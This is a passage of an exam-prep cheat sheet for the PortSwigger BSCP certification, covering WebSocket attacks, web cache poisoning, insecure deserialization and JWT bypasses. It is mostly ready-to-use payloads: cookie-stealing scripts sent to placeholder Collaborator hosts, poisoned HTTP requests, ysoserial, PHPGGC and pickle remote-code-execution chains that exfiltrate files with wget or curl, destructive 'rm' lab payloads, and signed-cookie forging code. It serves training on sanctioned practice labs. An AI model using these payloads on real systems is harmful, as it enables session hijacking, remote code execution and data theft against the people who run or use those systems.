| Quote/parenthesis filter bypass | Backtick-delimited JavaScript: `` alert`1` `` or `` document.location=`https://YOUR-COLLABORATOR.oastify.com/?c=`+document.cookie `` | Quotes or parentheses are escaped/filtered |
| `htmlEncode()` bypass | Mixed-case handler + backtick JS | Lab 2 frontend encoding blocks normal XSS payloads |
| SameSite=None hijacking | No CSRF token in WS handshake + cross-origin cookie attached | Lab 3 CSWSH; session cookie is `SameSite=None; Secure; HttpOnly` |
| Reconnect after handshake edit | Burp Repeater WebSocket tab → edit header → Connect/Reconnect → send frame | Handshake header changes only apply on a fresh connection |
| Exfil encoding | `encodeURIComponent(event.data)` in query string or `fetch(..., {method:'POST', mode:'no-cors', body: event.data})` | Chat history contains quotes/newlines; POST body avoids URL issues |

### Burp Workflow for WebSocket Labs & Exam

1. Open the chat page in Burp Browser, open Live Chat, and send a normal message.
2. Go to **Proxy → WebSocket history** (NOT HTTP history) and find the WebSocket handshake to `/chat`.
3. Right-click → **Send to Repeater**.
4. For the message-XSS lab: send the JSON message frame with the exam payload.
5. For the handshake/IP-blacklist lab: add `X-Forwarded-For: 1.1.1.1` to the handshake request, click **Connect/Reconnect**, then send the message frame.
6. For CSWSH: host the hijack script on the exploit server → **STORE** → **DELIVER TO VICTIM** → poll Collaborator/access logs for the password reset secret.

### Exam Checklist for WebSockets

| Item | Details |
| :-- | :-- |
| Find WS endpoint | Check WebSocket history in Burp Proxy (not HTTP history) |
| Check handshake | Look for `SameSite=None` cookies, missing CSRF token, `Origin` header |
| Test message XSS | Send `<img src=1 onerror=alert(1)>` through chat |
| Test handshake bypass | Add `X-Forwarded-For: 1.1.1.1`, reconnect |
| Test case bypass | Use `oNeRrOr`, `OnError`, `ONERROR` variants |
| Test encoding bypass | Use backticks: `` alert`1` `` or `` document.location=`...` `` |
| Exfiltrate data | Use `fetch()` in `onmessage` to send data to Collaborator |
| WebSocket as DOM source | If user input reaches `new WebSocket(...)`, also test DOM XSS |

## Web Cache Poisoning {#web-cache-poisoning}

Payloads collected from the PortSwigger Web Cache Poisoning labs and the BSCP study repos (DingyShark, botesjuan, py-us3r). Replace `YOUR-LAB-ID.web-security-academy.net`, `exploit-YOUR-ID.exploit-server.net`, `YOUR-COLLABORATOR.oastify.com`, `TARGET` and `EXPLOIT.net` with the exam values.

**Quick identification:** check `Cache-Control`, `Age`, `X-Cache`, `Vary` and look for `/resources/js/tracking.js` or `/js/geolocate.js` in the page source. First request normally gives `X-Cache: miss`, the second gives `X-Cache: hit`. Always test with a cache buster first, then remove it for the final poison.

**Cache buster quick reference**

| Situation | Cache buster to use |
| :-- | :-- |
| Query string is keyed | `?cb=random123` (use a fresh value every test) |
| Query string is unkeyed | Keyed header such as `Origin: https://cachebuster.example.com` |
| Header is unkeyed | Use a keyed query parameter or another keyed header |
| `Vary: User-Agent` | Unique `User-Agent` value while testing; final poison must use the victim's exact User-Agent |
| Param Miner | Enable `Add static/dynamic cache buster` and `Include cache busters in headers` |

**Exploit server body files (reuse across labs)**

File path for most labs: `/resources/js/tracking.js`

Basic proof:

```javascript
alert(document.cookie)
```

Simple cookie stealer:

```javascript
document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie
```

DingyShark image stealer:

```javascript
document.write('<img src="https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie+'" />')
```

botesjuan `document.location` variants:

```javascript
document.location='https://YOUR-COLLABORATOR.oastify.com/?cookies='+document.cookie;
document.location='https://YOUR-COLLABORATOR.oastify.com/?CacheCookies='+document.cookie;
document.location='https://YOUR-COLLABORATOR.oastify.com/?poisoncache='+document.cookie;
```

---

### Lab: Web cache poisoning with an unkeyed header

**Payloads**

Baseline cache check:

```http
GET / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

Param Miner target: `x-forwarded-host` -> `x-forwarded-host~%s.%h`

Poison with cache buster:

```http
GET /?cb=random123 HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
X-Forwarded-Host: exploit-YOUR-ID.exploit-server.net
```

**Exam payload**

```http
GET / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
X-Forwarded-Host: exploit-YOUR-ID.exploit-server.net
```

Exploit server file `/resources/js/tracking.js`:

```javascript
document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie
```

- The reflected script URL looks like `src="//exploit-YOUR-ID.exploit-server.net/resources/js/tracking.js"`; host the matching file on the exploit server.
- Verify with `?cb=random123` first, then delete the cache buster, send the poison request until `X-Cache: hit`, and open the normal lab URL.
- If the response resets, keep resending; short TTL means you may need to poison again.

---

### Lab: Web cache poisoning with an unkeyed cookie

**Payloads**

Find the cookie with Param Miner (`Guess cookies`):

```text
Identified parameter: fehost
```

Reflection check:

```http
GET /?cb=123 HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: fehost=anything
```

Response context:

```javascript
data = {"host":"YOUR-LAB-ID.web-security-academy.net","path":"/","frontend":"anything"}
```

Breakout payload:

```http
Cookie: fehost=sadf"-alert(1)-"asf
```

**Exam payload (cookie exfil)**

```http
Cookie: fehost=sadf"-fetch('https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie)-"asf
```

DingyShark closing-tag variant:

```http
Cookie: fehost=prod-cache-01"}</script><script>alert(1)</script>//
Cookie: fehost=prod-cache-01"}</script><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>//
```

- The cookie value is placed between double quotes inside `frontend`. `"` closes the string, `-alert(1)-` executes and subtracts, and the next `"` starts a string again.
- Test the exact context in DevTools console with `data = {"frontend": ""-alert()-""}` before poisoning.

---

### Lab: Web cache poisoning with multiple headers

**Payloads**

Test with a fresh cache buster:

```http
GET /resources/js/tracking.js?cb=123 HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
X-Forwarded-Host: exploit-YOUR-ID.exploit-server.net
X-Forwarded-Scheme: nothttps
```

DingyShark style (`http`/`nothttps` both trigger the redirect):

```http
GET /resources/js/tracking.js?cb=123 HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
X-Forwarded-Host: exploit-YOUR-ID.exploit-server.net
X-Forwarded-Scheme: http
```

**Exam payload**

```http
GET /resources/js/tracking.js HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
X-Forwarded-Host: exploit-YOUR-ID.exploit-server.net
X-Forwarded-Scheme: nothttps
```

Exploit server `/resources/js/tracking.js`:

```javascript
document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie
```

- `X-Forwarded-Scheme: nothttps` (or `http`) makes the app believe the request is not HTTPS and return a `302` redirect. `X-Forwarded-Host` controls the redirect destination.
- Both headers are needed; Param Miner will not find them in one pass because removing `X-Forwarded-Scheme` hides the effect of `X-Forwarded-Host`.
- Use a new cache-buster value each test, then remove `cb=123` and resend until the target path is poisoned.

---

### Lab: Targeted web cache poisoning using an unknown header

**Payloads**

Find the header with Param Miner (`Guess headers`): `X-Host`.

Leak the victim User-Agent by posting a comment:

```html
<img src="https://exploit-YOUR-ID.exploit-server.net/leak">
```

Check the exploit server access log for the request from the victim and copy the full `User-Agent`.

Test request with your own cache-buster User-Agent:

```http
GET / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
X-Host: exploit-YOUR-ID.exploit-server.net
User-Agent: Mozilla/5.0 cache-buster-random123
```

**Exam payload**

```http
GET / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
User-Agent: VICTIM-USER-AGENT-OF-EXAM-USER
X-Host: exploit-YOUR-ID.exploit-server.net
```

Exploit server `/resources/js/tracking.js`:

```javascript
document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie
```

- The response has `Vary: User-Agent`, so your own User-Agent only poisons your own cache entry. Use the victim's exact UA string for the final poison.
- `X-Host` overwrites the host used in the script URL, producing `//exploit-YOUR-ID.exploit-server.net/resources/js/tracking.js`.
- Comment HTML `<img src="https://exploit-YOUR-ID.exploit-server.net/log">` works in this lab because the comment section allows HTML.

---

### Lab: Web cache poisoning via an unkeyed query string

**Payloads**

The query string is not part of the cache key. Use `Origin` as the keyed cache buster:

```http
GET /?cb=asdfasfasfasf'/><script>alert(1)</script> HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Origin: https://cachebuster-werwerwer.example.com
```

Reflection appears in the canonical link:

```html
<link rel="canonical" href='//YOUR-LAB-ID.web-security-academy.net/?cb=asdfasfasfasf'/><script>alert(1)</script>'/>
```

**Exam payload (cookie exfil)**

```http
GET /?cb=x'/><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script> HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Origin: https://cachebuster-werwerwer.example.com
```

Then remove the `Origin` header and send the same poisoned path/query until the cache updates:

```http
GET /?cb=x'/><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script> HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

- `Cookie`, `Accept`, `Accept-Encoding` are also unkeyed in this lab and return `hit`; `Origin` is keyed and returns `miss`, so it is the safe cache buster.
- Cache-buster verification: fresh value -> `miss`, same request again -> `hit`, change value -> `miss`, repeat changed -> `hit`.
- Delete `Origin` and wait for `Age` to reset (for example from `Age: 30` down to `0`/`1`).

---

### Lab: Web cache poisoning via an unkeyed query parameter

**Payloads**

Param Miner (`Guess GET parameters`) finds `utm_content`.

Test with a keyed cache-buster parameter:

```http
GET /?cb=cachebuster-sadfsadfasdfsf HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

Reflection check:

```http
GET /?utm_content='/><script>alert(1)</script> HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

**Exam payload**

```http
GET /?utm_content='/><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script> HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

DingyShark short form:

```http
GET /?utm_content=123'/><script>alert(1)</script>
```

botesjuan `document.location` form:

```http
GET /?utm_content='/><script>document.location="https://YOUR-COLLABORATOR.oastify.com?c="+document.cookie</script>
```

- Only `utm_content` is excluded from the cache key here; `cb` is keyed, so use `cb` during testing and remove it for the real poison.
- Keep sending until `Age` is reset and the payload appears in the canonical link.

---

### Lab: Parameter cloaking

**Payloads**

See `/js/geolocate.js?callback=setCountryCookie` in every page source.

Confirm duplicate parameter handling first:

```http
GET /js/geolocate.js?callback=setCountryCookie&callback=alert(1) HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

Param Miner `Bulk scan -> Rails parameter cloaking scan` finds `utm_content`.

Test cloaking with `Origin` cache buster:

```http
GET /js/geolocate.js?callback=setCountryCookie&utm_content=fuzzer;callback=alert(1) HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Origin: https://cachebuster-werwerwer.example.com
```

**Exam payload (cookie exfil)**

```http
GET /js/geolocate.js?callback=setCountryCookie&utm_content=fuzzer;callback=document.location='https://YOUR-COLLABORATOR.oastify.com/?c='%2bdocument.cookie%3b HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Origin: https://cachebuster-werwerwer.example.com
```

URL-decoded value:

```http
callback=document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie;
```

Final poison (remove `Origin` header):

```http
GET /js/geolocate.js?callback=setCountryCookie&utm_content=fuzzer;callback=document.location='https://YOUR-COLLABORATOR.oastify.com/?c='%2bdocument.cookie%3b HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

- The cache parses `&` only, so it sees `callback=setCountryCookie` as the key and excludes the unkeyed `utm_content`. The back-end also parses `;`, so `callback=` after `utm_content` overrides the original callback.
- `%2b` and `%3b` preserve `+` and `;` in the URL. Keep resending until `Age` resets and `document.location=...` appears instead of `setCountryCookie(...)`.
- `?callback=alert(1)` alone is not exploitation because `callback` is keyed; changing it changes the cache key and no victim requests that URL.

---

### Lab: Web cache poisoning via a fat GET request

**Payloads**

Harmless body test first (`callback=arbitraryFunction` = 26 bytes):

```http
GET /js/geolocate.js?callback=setCountryCookie&cb=probe001 HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 26

callback=arbitraryFunction
```

Confirmed poison (`callback=alert(1)` = 17 bytes):

```http
GET /js/geolocate.js?callback=setCountryCookie HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 17

callback=alert(1)
```

**Exam payload (body cookie exfil)**

```http
GET /js/geolocate.js?callback=setCountryCookie HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: BODY_LENGTH

callback=document.location='https://YOUR-COLLABORATOR.oastify.com/?c='%2bdocument.cookie%3b
```

- Use Burp `Update Content-Length` or manually count bytes; `application/x-www-form-urlencoded` needs `%2b` and `%3b` for literal `+` and `;`.
- The cache key ignores the GET body, while the back-end parses the body parameter and overrides `callback=setCountryCookie`.
- Remove the `cb` cache buster for the final poisoning request and send until `X-Cache: miss` at `Age: 0` stores the malicious body response, then resend to confirm `X-Cache: hit`.

---

### Lab: Web cache poisoning via URL normalization

**Payloads**

Raw path (poison request):

```http
GET /random</p><script>alert(1)</script><p>foo HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

Response contains:

```html
<p>Not Found: /random</p><script>alert(1)</script><p>foo</p>
```

Deliver percent-encoded URL to victim within the TTL:

```text
https://YOUR-LAB-ID.web-security-academy.net/random%3C/p%3E%3Cscript%3Ealert(1)%3C/script%3E%3Cp%3Efoo
```

**Exam payload (cookie exfil)**

Raw poison path:

```text
/random</p><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script><p>foo
```

Encoded victim URL:

```text
https://YOUR-LAB-ID.web-security-academy.net/random%3C/p%3E%3Cscript%3Edocument.location%3D%27https%3A%2F%2FYOUR-COLLABORATOR.oastify.com%2F%3Fc%3D%27%2Bdocument.cookie%3C%2Fscript%3E%3Cp%3Efoo
```

DingyShark simple variant:

```text
/random"><script>alert(1)</script>
```

- The cache decodes/normalizes the path when building its key. Poison using the raw path (miss), then the victim requests the percent-encoded path which normalizes to the same cached key and receives the poisoned response.
- TTL here is short (`max-age=10`), so re-poison if needed.

---

### Lab: Web cache poisoning via ambiguous requests

**Payloads**

Duplicate `Host` headers:

```http
GET / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Host: exploit-YOUR-ID.exploit-server.net
```

With a `Host` header targeting the tracking script:

```http
GET /resources/js/tracking.js HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Host: exploit-YOUR-ID.exploit-server.net
```

**Exam payload**

```http
GET / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Host: exploit-YOUR-ID.exploit-server.net
```

Exploit server `/resources/js/tracking.js`:

```javascript
document.location='https://YOUR-COLLABORATOR.oastify.com/?CacheCookies='+document.cookie;
```

- The front-end/cache validates the first `Host`; the back-end uses the second `Host` and reflects it in the absolute script URL. Host the matching `/resources/js/tracking.js` file on the exploit server and poison `/` until the victim gets the malicious script.
- Also try `X-Forwarded-Host` / `X-Forwarded-Server` when direct `Host` manipulation is rejected.

---

### Flexible Exam Payloads & Notes

Universal request skeleton:

```http
GET /PATH?PARAM=PAYLOAD&cb=CACHEBUSTER HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
X-Forwarded-Host: exploit-YOUR-ID.exploit-server.net
X-Forwarded-Scheme: nothttps
X-Host: exploit-YOUR-ID.exploit-server.net
Origin: https://cachebuster.example.com
```

Use only the relevant headers/parameters from the skeleton for the lab you are solving.

XSS payloads for cached reflection contexts:

```html
<script>alert(document.cookie)</script>
<script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
"><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
'/><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
</script><script>document.location='https://YOUR-COLLABORATOR.oastify.com/?c='+document.cookie</script>
```

**Exam checklist**

| Step | Check / Action |
| :-- | :-- |
| 1 | Look for `Cache-Control`, `Age`, `X-Cache`, `Vary` and `/resources/js/tracking.js` or `/js/geolocate.js` in source |
| 2 | Confirm miss -> hit with a fresh request; note TTL (`max-age`) |
| 3 | Find a keyed cache buster first (`?cb=random`, `Origin`, or a keyed header) |
| 4 | Run Param Miner: Guess headers, Guess cookies, Guess GET parameters, Rails parameter cloaking scan |
| 5 | Find an unkeyed input that changes the response; inspect exact reflection context |
| 6 | Test harmless payload (`arbitraryFunction` / `alert(1)` with cache buster) |
| 7 | Remove cache buster, resend poison request multiple times (often 5-10+ times) until cached |
| 8 | For `Vary: User-Agent`, leak victim UA and use exact UA in final request |
| 9 | Verify cached response with `X-Cache: hit` / `Age` reset, then load victim URL or wait for victim |
| 10 | If TTL expires before victim visits, re-poison and keep sending |

**Common pitfalls**

- Do not poison the normal URL while testing; use a cache buster that is actually keyed (`miss` -> `hit` -> change value -> `miss`).
- A fresh cache-buster value must be used after every test because each value has its own stored response.
- If you see `/resources/js/tracking.js` without `X-Cache`, do not assume cache poisoning is present.
- Parameter cloaking requires `;` and often `%2b` / `%3b` encoding in HTTP requests.
- Fat GET needs a blank line after headers, matching `Content-Length`, and `Content-Type: application/x-www-form-urlencoded`.
- URL normalization payload: poison the raw path, deliver the percent-encoded path quickly before the short TTL expires.
- OOB exfil: use Burp Collaborator or exploit server `/resources/js/tracking.js` with placeholders replaced before storing/delivering the exploit.

## Insecure Deserialization {#insecure-deserialization}

Payloads and workflow from the verified write-up ([Insecure Deserialization](/posts/insecuredeserialization/)), the three BSCP study sources (py-us3r, DingyShark, botesjuan), and PortSwigger Academy.

> **Exam warning - do not reuse destructive lab payloads.** In the PortSwigger labs, the goal is usually to delete user `carlos` or `/home/carlos/morale.txt`. Those actions are intentionally destructive and dangerous in the exam. In the BSCP exam, use the same deserialization or gadget-chain entry point but replace the final action with reading `/home/carlos/secret` and exfiltrating it to Burp Collaborator or your exploit server. Do not run `rm /home/carlos/morale.txt`, do not call delete-user endpoints, and do not unlink files during the exam.

### Lab Payloads - Destructive, Lab Use Only

#### Lab Payload Type 1: Delete the User `carlos` (Admin Takeover)

The first lab class is simple PHP property tampering. Change `admin` from `b:0` to `b:1`:

```text
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:1;}
```

If the application uses a loose comparison `==` against the admin token, try PHP type juggling by changing the token from a string to integer `0`:

```text
O:4:"User":2:{s:8:"username";s:13:"administrator";s:12:"access_token";i:0;}
```

The lab finishes by using the gained admin access to delete `carlos`:

```http
GET /admin/delete?username=carlos HTTP/2
```

**Do not use in the exam:** deleting an account is destructive and is not the exam objective. Use the same tampering technique to access admin functionality or read the target secret instead.

#### Lab Payload Type 2: Delete `/home/carlos/morale.txt`

The remaining lab payloads all finish by deleting `/home/carlos/morale.txt`. They are useful for learning the mechanics, but **do not send these destructive payloads in the exam**.

**PHP - abuse application functionality (`avatar_link`):**

```text
O:4:"User":3:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"gqsno6y0991srmdswuv90jqltje78vev";s:11:"avatar_link";s:23:"/home/carlos/morale.txt";}
```

Triggered with `POST /my-account/delete`. In the lab this deletes the avatar path and solves the lab; in the exam it would delete your own account and is not useful.

**PHP - arbitrary object injection (`CustomTemplate`):**

```text
O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}
```

`__destruct()` calls `file_exists($lock_file_path)` and then `unlink($lock_file_path)`. Exam-safe alternative: find a gadget or application feature that reads `/home/carlos/secret` or executes an exfiltration command instead of deleting a file.

**Java - ysoserial:**

```bash
java -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64 -w 0
```

**PHP - PHPGGC Symfony:**

```bash
php phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64 -w 0
```

**Ruby - documented Marshal gadget chain:**

```bash
ruby ruby_gen.rb 'rm /home/carlos/morale.txt'
# Base64-encode the Marshal output and place it in the session cookie.
```

### Exam-Safe Payloads from the Three Study Sources

The safe rule for all three sources: keep the serialized object or gadget chain, but change the final action to read and exfiltrate the secret.

| Lab action | Exam-safe replacement |
| :-- | :-- |
| Delete user `carlos` | Use the auth bypass/admin access to read `/home/carlos/secret` or reach the admin-only secret page; never call `/admin/delete` |
| `rm /home/carlos/morale.txt` | Execute `wget`/`curl` to send `/home/carlos/secret` to Burp Collaborator or your exploit server |
| `unlink('/home/carlos/morale.txt')` | Do not use the file-deletion path in the exam; find a read/exfiltration gadget or class method |
| `id` / `whoami` proof | Use a benign OAST callback (`wget`/`curl` to your Collaborator) and then exfiltrate the secret |

#### 1. py-us3r - Lab Prioritisation and Workflow

The [py-us3r BSCP Roadmap](https://py-us3r.github.io/bscp-roadmap-bscproadmap/#deserialization) lists the core exam-relevant PortSwigger deserialization labs:

- `Arbitrary object injection in PHP`
- `Exploiting Java deserialization with Apache Commons`
- `Exploiting PHP deserialization with a pre-built gadget chain`

Workflow from that roadmap:

1. Do the labs twice - once while writing up the solution and again while taking exam notes.
2. After the core labs, practise the mystery labs until the patterns are comfortable.
3. In the exam, apply the same three patterns but do not reuse the lab's destructive objective.

Exam-safe substitutions for the py-us3r lab list:

- **PHP arbitrary object injection:** use the source disclosure and magic method to reach RCE/read, then exfiltrate `/home/carlos/secret`; do not use `unlink()` on `morale.txt`.
- **Java Apache Commons:** generate an OAST exfiltration payload with ysoserial instead of `rm` (see botesjuan section below).
- **PHP pre-built gadget chain:** use PHPGGC with an exfiltration command and sign the token if an HMAC is used.

#### 2. DingyShark - Java Deserialization Scanner + ysoserial

DingyShark's notes recommend installing **Java Deserialization Scanner** in Burp Suite and using **ysoserial** for Java payloads. They note that the Java JDK should be at least version 11.

Lab example from DingyShark:

```bash
java -jar ysoserial-all.jar CommonsCollections2 "rm /home/carlos/morale.txt" | gzip -f | base64 -w 0
```

**Exam-safe Java payload (replace the destructive command):**

```bash
# Plain Base64 - most common for a session cookie
java -jar ysoserial-all.jar CommonsCollections2 'wget http://OASTIFY.COM --post-file=/home/carlos/secret' | base64 -w 0

# Optional gzip variant only when the target expects gzip-compressed serialized data
java -jar ysoserial-all.jar CommonsCollections2 'wget http://OASTIFY.COM --post-file=/home/carlos/secret' | gzip -f | base64 -w 0
```

- Use `CommonsCollections2`/`4` for commons-collections4 targets, or `CommonsCollections1/3/5/6/7` for commons-collections 3.x targets.
- On Java 16+, add the required `--add-opens` flags; JDK 11 avoids most of these issues.
- Replace the session cookie with the generated Base64 string, URL-encode `+`, `/`, and `=` if needed, and check your Collaborator/OG for the exfiltrated secret.

**Exam-safe Ruby payload from DingyShark's approach:** use the documented vakzz chain from [devcraft.io](https://devcraft.io/2021/01/07/universal-deserialisation-gadget-for-ruby-2-x-3-x.html) with an exfiltration command instead of `rm`:

```bash
ruby ruby_gen.rb 'wget http://OASTIFY.COM --post-file=/home/carlos/secret'
```

Run the generator with a Ruby version matching the target (Ruby 2.7 in the lab), then Base64-encode the Marshal output and put it in the `session` cookie. A `500` response with a Ruby traceback is expected; verify the Collaborator hit.

#### 3. botesjuan - Practice-Exam `admin-prefs` and Symfony HMAC

botesjuan's notes describe the BSCP practice-exam deserialization scenario:

1. Intercept the admin panel request and find the serialized cookie named `admin-prefs`.
2. Use the **Burp Deserialization Scanner** to identify the serialized Java object.
3. Use ysoserial with a Collaborator exfiltration payload instead of a destructive command.
4. Ignore a `500 Internal Server Error`; check the OASTIFY/Collaborator interaction log.

**Practice-exam exam-safe Java payload:**

```bash
java -jar /opt/ysoserial/ysoserial.jar CommonsCollections3 'wget http://OASTIFY.COM --post-file=/home/carlos/secret' | base64 -w 0
```

If `ysoserial` fails with an illegal-access error, switch to Java 11 or add the required `--add-opens` flags.

**Symfony PHP pre-built gadget chain (safe version):**

1. Request `/cgi-bin/phpinfo.php` and find the leaked `SECRET_KEY`.
2. Send an invalid signed cookie to leak the framework version from the error (`Symfony Version: 4.3.6`).
3. Generate a payload that exfiltrates the secret instead of deleting `morale.txt`:

```bash
php phpggc Symfony/RCE4 exec 'wget http://OASTIFY.COM --post-file=/home/carlos/secret' | base64 -w 0
```

4. Sign the exact Base64 token with the leaked key:

```php
<?php
$object = "OBJECT-GENERATED-BY-PHPGGC";
$secretKey = "LEAKED-SECRET-KEY-FROM-PHPINFO.PHP";
$cookie = urlencode('{"token":"' . $object . '","sig_hmac_sha1":"' . hash_hmac('sha1', $object, $secretKey) . '"}');
echo $cookie;
?>
```

5. Replace the `session` cookie and send the request.

Notes:

- Decide whether the PHPGGC output includes a trailing newline (`Cg==`). The newline is part of the token string if present and must be signed exactly as sent.
- botesjuan's key exam tip: in the exam, read the source code to identify `unserialize()` and use PHPGGC to extract the secret out-of-band instead of deleting a file.
- In the exam, verify the result in the Collaborator/exploit-server log; do not rely only on the HTTP response.

### Additional Exam-Safe Cookbook

#### PHP - signed cookie with safe exfiltration

```bash
php phpggc Symfony/RCE4 exec 'wget http://OASTIFY.COM --post-file=/home/carlos/secret' | base64 -w 0
```

```php
<?php
$object = "BASE64-FROM-PHPGGC";
$secretKey = "LEAKED-SECRET-KEY";
$cookie = urlencode('{"token":"' . $object . '","sig_hmac_sha1":"' . hash_hmac('sha1', $object, $secretKey) . '"}');
echo $cookie;
?>
```

#### PHP - PHAR deserialization with safe exfiltration

```bash
phpggc -p phar Symfony/RCE4 exec 'wget http://OASTIFY.COM --post-file=/home/carlos/secret' -o exploit.phar
```

Upload the PHAR (it can be renamed to `.jpg`), then trigger the filesystem operation with:

```text
phar://uploads/<UPLOADED-FILE>
```

#### Python - Pickle safe exfiltration

```python
import pickle, base64, os

class RCE:
    def __reduce__(self):
        return os.system, ("wget http://OASTIFY.COM --post-file=/home/carlos/secret",)

print(base64.b64encode(pickle.dumps(RCE())).decode())
```

#### Python - JSONPickle safe exfiltration

```python
import jsonpickle, os

class RCE:
    def __reduce__(self):
        return os.system, ("wget http://OASTIFY.COM --post-file=/home/carlos/secret",)

print(jsonpickle.encode(RCE()))
```

#### Alternative exfiltration commands

```bash
wget http://OASTIFY.COM --post-file=/home/carlos/secret
curl -X POST --data-binary @/home/carlos/secret http://OASTIFY.COM
```

### Exam Workflow

1. Inspect cookies such as `session` and `admin-prefs`, plus hidden fields and serialized imports.
2. URL-decode and Base64-decode; identify PHP (`O:`/`a:`), Java (`rO0AB`), Ruby (`BAh`), Python (`gAS`/pickle bytes), or PHAR (`phar://`).
3. Test the simplest non-destructive manipulation first: change a role/admin flag or type-juggle a token. Do not call delete-user endpoints.
4. Look for source disclosure (`file.php~`, `.bak`), magic methods, framework/version leaks, and signing keys (`phpinfo.php`).
5. Choose the matching gadget chain/tool: ysoserial, PHPGGC, documented Ruby chain, Python `__reduce__`, or PHAR.
6. Replace the lab's `rm`/delete action with the safe exfiltration command reading `/home/carlos/secret`.
7. If the token is signed, compute the HMAC over the exact token bytes and send the signed cookie.
8. Treat `500` as potentially successful; verify OOB Collaborator/exploit-server logs and exfiltrated secret.

### Exam Checklist

- [ ] Checked session/preferences cookies and decoded them?
- [ ] Identified the serialization format and backend language?
- [ ] Tried non-destructive property tampering first?
- [ ] Avoided deleting `carlos` or `/home/carlos/morale.txt`?
- [ ] Located source disclosure, magic methods, framework version, or leaked `SECRET_KEY`?
- [ ] Selected the correct gadget chain for the installed library/framework version?
- [ ] Replaced the lab command with a read/exfiltration command for `/home/carlos/secret`?
- [ ] Correctly Base64/URL-encoded (and gzip-encoded if required) the payload?
- [ ] Signed the exact token bytes if HMAC-protected?
- [ ] Checked Collaborator/exploit-server logs after a `500` response?

## Information Disclosure {#information-disclosure}

> **TODO** - add Information Disclosure payloads.

## Business Logic Vulnerabilities {#business-logic-vulnerabilities}

> **TODO** - add Business Logic Vulnerabilities payloads.

## HTTP Host Header {#http-host-header}

> **TODO** - add HTTP Host Header payloads.

## OAuth {#oauth}

> **TODO** - add OAuth payloads.

## File Upload Vulnerabilities {#file-upload-vulnerabilities}

> **TODO** - add File Upload Vulnerabilities payloads.

## JWT {#jwt}

Payloads and workflows from the verified write-up ([JWT](/posts/jwt/)) plus the JWT Editor steps from the BSCP study repos. Use the **JWT Editor** (or JSON Web Tokens) Burp extension. Universal check order: (1) signature verified? (2) `alg: none` accepted? (3) weak symmetric key? (4) `jwk` injection? (5) `jku` injection? (6) `kid` path traversal.

### Lab: JWT authentication bypass via unverified signature

**Payloads**

```text
# 1. confirm — append junk to the signature, request still accepted:
<HEADER>.<PAYLOAD>.<SIGNATURE>wwww

# 2. exploit — decode the payload, set sub=administrator, re-encode (signature untouched):
<HEADER>.eyJpc3MiOiJwb3J0c3dpZ2dlciIsImV4cCI6MTc5MTc5MTgwNSwic3ViIjoiYWRtaW5pc3RyYXRvciJ9.<ORIGINAL-SIGNATURE>
```

### Lab: JWT authentication bypass via flawed signature verification

**Payloads**

```json
{
    "kid": "<KEEP-ORIGINAL-KID>",
    "alg": "none"
}
```

```text
<NEW-HEADER-BASE64>.<PAYLOAD-BASE64>.
```

- Always keep the trailing `.` — it represents the now-empty signature. Use when the server rejects garbage-appended signatures but accepts unsigned ones.

### Lab: JWT authentication bypass via weak signing key

**Payloads**

```bash
hashcat -a 0 -m 16500 <full_jwt_token> <wordlist>
# wordlists: rockyou.txt (DingyShark) or https://github.com/wallarm/jwt-secrets
```

- Symmetric (HS256) tokens only. The lab secret was `secret1` — **base64-encode it** before pasting into the JWT Editor symmetric key (`k` field), set `"sub": "administrator"`, sign, send.

### Lab: JWT authentication bypass via jwk header injection

**Payloads**

```text
JWT Editor → Keys → New RSA Key → Generate
Repeater → JSON Web Token tab → Attack (bottom) → Embed JWK → select your key → OK
